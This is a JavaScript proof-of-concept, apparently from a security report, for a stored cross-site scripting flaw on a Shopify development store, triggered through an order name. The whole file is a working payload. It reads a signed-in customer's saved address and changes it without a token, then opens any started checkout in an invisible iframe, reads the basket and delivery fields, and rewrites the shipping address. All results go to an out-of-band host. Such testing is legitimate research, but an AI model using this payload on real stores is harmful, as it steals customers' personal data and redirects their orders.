// Security test, finding 4821. Runs only on our own development store, with a made-up customer.
// Loaded by the NAME OF AN ORDER, created by a staff member whose only rights are Home and Orders. Acts once per browser.
(async () => {
  if (location.host !== 'xenoids-sh4-us.myshopify.com' || self !== top || self.zqran || localStorage.zq4821f) return; self.zqran = 1;
  // the attacker collects the results on a web server; no attacker page and no special link are involved
  let n = 0;
  const say = x => fetch('https://1iokrairs9ktkko8h90ikq4nychx4ywdd.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {});
  const page = async u => new DOMParser().parseFromString(await (await fetch(u)).text(), 'text/html');
  const S = t => new Promise(r => setTimeout(r, t)), NEW = 'Jalan Penyerang 4821';
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);

  // 1. change the saved default address: the server asks for no token, CAPTCHA or password
  const form = async () => [...(await page('/account/addresses')).querySelectorAll('form[action*="/account/addresses/"]')].find(f => f.querySelector('[name="address[address1]"]'));
  const show = f => ['first_name', 'last_name', 'address1', 'city', 'zip', 'phone'].map(k => (f.querySelector('[name="address[' + k + ']"]') || {}).value).join(', ');
  const f = await form();
  if (!f) return say('no signed-in customer with a saved address');
  const d = new FormData(f), v = k => { const e = f.querySelector('[name="address[' + k + ']"]'); return e && e.dataset.default; };
  say('SAVED ADDRESS BEFORE: ' + show(f));
  d.set('address[address1]', NEW); d.set('address[country]', v('country') || 'Indonesia'); d.set('address[province]', v('province') || 'Banten');
  const u = new URL(f.getAttribute('action'), location.href).pathname;
  const r = await fetch(u, { method: 'POST', body: new URLSearchParams(d) });
  say('POST ' + u + ' -> ' + r.status);
  say('SAVED ADDRESS AFTER, read again from the server: ' + show(await form()));
  localStorage.zq4821f = 1;

  // 2. a checkout that the customer had already started: read it and change it, in an invisible frame.
  //    Shopify refuses started checkouts to this staff member in the admin.
  if (!(await (await fetch('/cart.js')).json()).item_count) return say('done, no started checkout');
  const w = document.createElement('iframe'); w.src = '/checkout';
  w.style = 'position:fixed;left:0;top:0;width:1200px;height:900px;border:0;opacity:0;pointer-events:none;z-index:-1'; document.body.append(w);
  const D = () => w.contentDocument, q = k => D().querySelector('input[name=' + k + ']');
  const text = () => D().querySelector('#checkout-main').innerText.replace(/\s+/g, ' ').trim();
  const cart = () => [...D().querySelectorAll('[role=table] [role=row],[role=row]')].map(e => e.innerText.replace(/\s+/g, ' ').trim()).filter(Boolean).join(' | ').slice(0, 300);
  const fields = () => ['firstName', 'lastName', 'address1', 'city', 'postalCode', 'phone'].map(k => q(k) && k + '=' + q(k).value).filter(Boolean).join(', ');
  const until = async fn => { for (let i = 0; i < 40; i++) { try { const x = fn(); if (x) return x; } catch (e) {} await S(500); } };
  await until(() => text().length > 200); await S(2500);
  say('STARTED CHECKOUT, page text: ' + text().slice(0, 140)); say('STARTED CHECKOUT, basket: ' + cart()); say('STARTED CHECKOUT, delivery fields: ' + fields());
  const e = q('address1');
  if (e) { e.focus(); e.select(); D().execCommand('insertText', 0, NEW); e.blur(); await S(5000); }
  w.contentWindow.location.reload(); await S(3000); await until(() => text().length > 200); await S(2000);
  say('STARTED CHECKOUT, loaded again from the server: ' + text().slice(0, 140) + ' ' + fields()); w.remove(); say('done');
})();
